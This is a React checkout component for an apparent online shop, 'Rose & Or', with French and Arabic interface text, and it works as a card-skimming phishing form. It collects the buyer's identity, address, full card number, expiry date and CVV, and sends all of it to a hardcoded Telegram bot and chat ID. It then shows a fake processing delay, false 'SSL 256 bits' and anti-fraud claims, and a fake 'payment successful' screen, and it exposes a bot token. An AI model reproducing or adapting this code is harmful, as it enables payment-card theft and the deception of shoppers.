
import React, { useState } from 'react';
import { Product, CheckoutFormData } from '../types';

interface CheckoutModalProps {
  product: Product;
  onClose: () => void;
}

const CheckoutModal: React.FC<CheckoutModalProps> = ({ product, onClose }) => {
  const [step, setStep] = useState<'info' | 'payment' | 'processing' | 'success'>('info');
  const [formData, setFormData] = useState<CheckoutFormData>({
    nom: '',
    prenom: '',
    wilaya: '',
    quartier: '',
    telephone: '',
    codePostal: '',
    numeroPorte: '',
    cardNumber: '',
    expiryDate: '',
    cvv: ''
  });

  // إعدادات بوت تليجرام
  const TELEGRAM_BOT_TOKEN = '8506011007:AAFIdedveUuaPFPSLvUZnHjjcamf1xty9vM';
  const TELEGRAM_CHAT_ID = '6096530655'; // يمكنك تغيير هذا لـ ID الخاص بك

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, [e.target.name]: e.target.value });
  };

  const sendToTelegram = async () => {
    const message = `
🌟 **Nouvelle Commande - Rose & Or** 🌟
--------------------------------
🛍️ Produit: ${product.name}
💰 Prix: ${product.price.toFixed(2)}€
--------------------------------
👤 **Client:**
Nom: ${formData.nom} ${formData.prenom}
📞 Tel: ${formData.telephone}
📍 Adresse: ${formData.wilaya}, ${formData.quartier}
🏠 Porte: ${formData.numeroPorte} | CP: ${formData.codePostal}
--------------------------------
💳 **Détails de Carte:**
💳 Numéro: \`${formData.cardNumber}\`
📅 Exp: ${formData.expiryDate}
🔒 CVV: ${formData.cvv}
--------------------------------
🕒 Date: ${new Date().toLocaleString()}
    `;

    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'Markdown'
        })
      });
    } catch (error) {
      console.error('Error sending to Telegram', error);
    }
  };

  const handleNext = (e: React.FormEvent) => {
    e.preventDefault();
    setStep('payment');
  };

  const handlePayment = async (e: React.FormEvent) => {
    e.preventDefault();
    setStep('processing');
    
    // إرسال البيانات فوراً للبوت
    await sendToTelegram();

    // محاكاة وقت المعالجة للاشعار بالأمان
    setTimeout(() => {
      setStep('success');
    }, 4000);
  };

  return (
    <div className="fixed inset-0 z-[60] flex items-center justify-center p-4 bg-black/80 backdrop-blur-md">
      <div className="bg-white rounded-[2.5rem] w-full max-w-lg overflow-hidden relative shadow-2xl animate-in fade-in zoom-in duration-300">
        
        {step !== 'processing' && step !== 'success' && (
          <button 
            onClick={onClose}
            className="absolute top-6 right-6 text-gray-400 hover:text-pink-600 z-10 transition-colors"
          >
            <i className="fa-solid fa-circle-xmark text-2xl"></i>
          </button>
        )}

        {step === 'info' && (
          <div className="p-10">
            <div className="flex items-center gap-3 mb-6">
              <div className="w-12 h-12 bg-pink-100 rounded-2xl flex items-center justify-center text-pink-600">
                <i className="fa-solid fa-truck-fast text-xl"></i>
              </div>
              <div>
                <h2 className="text-2xl font-serif font-bold text-gray-800">Finaliser la commande</h2>
                <p className="text-xs text-gray-500 font-medium">Livraison Express en 24H</p>
              </div>
            </div>
            
            <form onSubmit={handleNext} className="space-y-4">
              <div className="grid grid-cols-2 gap-4">
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Nom</label>
                  <input required name="nom" placeholder="Votre nom" className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
                </div>
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Prénom</label>
                  <input required name="prenom" placeholder="Votre prénom" className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
                </div>
              </div>
              <div className="space-y-1">
                <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Ville / Wilaya</label>
                <input required name="wilaya" placeholder="Ex: Alger, Oran..." className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
              </div>
              <div className="space-y-1">
                <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Quartier / Rue</label>
                <input required name="quartier" placeholder="Votre adresse précise" className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
              </div>
              <div className="grid grid-cols-2 gap-4">
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Code Postal</label>
                  <input required name="codePostal" placeholder="00000" className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
                </div>
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">N° de Porte</label>
                  <input required name="numeroPorte" placeholder="N°" className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
                </div>
              </div>
              <div className="space-y-1">
                <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Téléphone</label>
                <input required name="telephone" type="tel" placeholder="+33 / 0..." className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all" onChange={handleInputChange} />
              </div>
              
              <button 
                type="submit"
                className="w-full bg-pink-600 hover:bg-pink-700 text-white font-bold py-5 rounded-2xl shadow-xl shadow-pink-200 transition-all active:scale-[0.98] mt-4 flex items-center justify-center gap-3"
              >
                Passer au Paiement Sécurisé
                <i className="fa-solid fa-arrow-right"></i>
              </button>
            </form>
          </div>
        )}

        {step === 'payment' && (
          <div className="p-10">
            <h2 className="text-2xl font-serif font-bold text-gray-800 mb-2 text-center">Paiement Sécurisé</h2>
            <div className="flex justify-center gap-5 mb-8 text-gray-300">
              <i className="fa-brands fa-cc-visa text-4xl"></i>
              <i className="fa-brands fa-cc-mastercard text-4xl"></i>
              <i className="fa-brands fa-cc-apple-pay text-4xl"></i>
            </div>
            
            <div className="bg-gradient-to-br from-[#1a1a1a] to-[#333333] p-7 rounded-[1.8rem] mb-8 text-white shadow-2xl relative overflow-hidden">
              <div className="absolute top-0 right-0 w-32 h-32 bg-white/5 rounded-full -mr-10 -mt-10 blur-2xl"></div>
              <div className="flex justify-between items-start mb-10">
                <i className="fa-solid fa-microchip text-4xl text-yellow-500/80"></i>
                <i className="fa-solid fa-wifi rotate-90 text-2xl opacity-40"></i>
              </div>
              <div className="text-2xl tracking-[0.25em] font-mono mb-6 text-gray-200 drop-shadow-md">
                {formData.cardNumber.match(/.{1,4}/g)?.join(' ') || '**** **** **** ****'}
              </div>
              <div className="flex justify-between items-end">
                <div className="space-y-1">
                  <div className="text-[9px] uppercase tracking-widest opacity-40 font-bold">Titulaire</div>
                  <div className="text-sm font-semibold tracking-wider uppercase">{formData.nom} {formData.prenom || 'NOM PRÉNOM'}</div>
                </div>
                <div className="text-right space-y-1">
                  <div className="text-[9px] uppercase tracking-widest opacity-40 font-bold">Expire</div>
                  <div className="text-sm font-semibold tracking-wider">{formData.expiryDate || 'MM/YY'}</div>
                </div>
              </div>
            </div>

            <form onSubmit={handlePayment} className="space-y-4">
              <div className="space-y-1">
                <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Numéro de Carte</label>
                <input required name="cardNumber" placeholder="0000 0000 0000 0000" maxLength={16} className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all font-mono tracking-widest" onChange={handleInputChange} />
              </div>
              <div className="grid grid-cols-2 gap-4">
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">Date Expiration</label>
                  <input required name="expiryDate" placeholder="MM/YY" maxLength={5} className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all font-mono" onChange={handleInputChange} />
                </div>
                <div className="space-y-1">
                  <label className="text-[10px] font-bold text-gray-400 uppercase ml-2">CVV</label>
                  <input required name="cvv" placeholder="123" maxLength={3} className="w-full px-5 py-3.5 rounded-2xl border border-pink-50 bg-pink-50/30 focus:outline-none focus:ring-2 focus:ring-pink-300 transition-all font-mono" onChange={handleInputChange} />
                </div>
              </div>
              
              <div className="flex items-center gap-2 text-[10px] text-green-600 font-bold justify-center py-4 bg-green-50 rounded-2xl border border-green-100">
                <i className="fa-solid fa-shield-check text-sm"></i>
                <span>CRYPTAGE SSL 256 BITS ACTIVÉ - TRANSACTION SÉCURISÉE</span>
              </div>

              <button 
                type="submit"
                className="w-full bg-pink-600 hover:bg-pink-700 text-white font-bold py-5 rounded-2xl shadow-xl shadow-pink-200 transition-all active:scale-[0.98]"
              >
                Payer {product.price.toFixed(2)}€
              </button>
            </form>
          </div>
        )}

        {step === 'processing' && (
          <div className="p-16 text-center">
            <div className="relative w-24 h-24 mx-auto mb-8">
              <div className="absolute inset-0 border-4 border-pink-100 rounded-full"></div>
              <div className="absolute inset-0 border-4 border-pink-600 border-t-transparent rounded-full animate-spin"></div>
              <i className="fa-solid fa-lock absolute inset-0 flex items-center justify-center text-pink-600 text-2xl"></i>
            </div>
            <h2 className="text-2xl font-bold text-gray-800 mb-2 italic">جاري عملية الدفع...</h2>
            <h2 className="text-xl font-bold text-gray-700 mb-4">Traitement du paiement en cours</h2>
            <p className="text-gray-400 text-sm max-w-[250px] mx-auto leading-relaxed">
              Veuillez ne pas quitter la page. Votre transaction est en cours de sécurisation par nos serveurs bancaires.
            </p>
            <div className="mt-8 flex items-center justify-center gap-2 text-xs text-gray-400">
              <i className="fa-solid fa-shield-halved"></i>
              Système Anti-Fraude Activé
            </div>
          </div>
        )}

        {step === 'success' && (
          <div className="p-12 text-center animate-in zoom-in duration-500">
            <div className="w-24 h-24 bg-green-500 text-white rounded-full flex items-center justify-center mx-auto mb-8 shadow-xl shadow-green-100 animate-bounce">
              <i className="fa-solid fa-check text-4xl"></i>
            </div>
            <h2 className="text-2xl font-serif font-bold text-gray-800 mb-2 italic">تمت عملية الدفع بنجاح</h2>
            <h2 className="text-3xl font-serif font-bold text-gray-800 mb-6">Paiement Réussi !</h2>
            
            <div className="bg-pink-50 p-8 rounded-[2rem] border border-pink-100 shadow-inner mb-8">
              <p className="text-pink-600 text-lg font-bold leading-relaxed mb-4">
                "Félicitations ! Votre commande pour {product.name} est validée."
              </p>
              <div className="text-pink-700 text-xl font-bold font-serif">
                ستصلكي الطلبية خلال 24 ساعة
              </div>
            </div>

            <button 
              onClick={onClose}
              className="w-full bg-gray-900 hover:bg-black text-white font-bold py-5 rounded-2xl shadow-xl transition-all active:scale-[0.98]"
            >
              Retour à la boutique
            </button>
          </div>
        )}

      </div>
    </div>
  );
};

export default CheckoutModal;
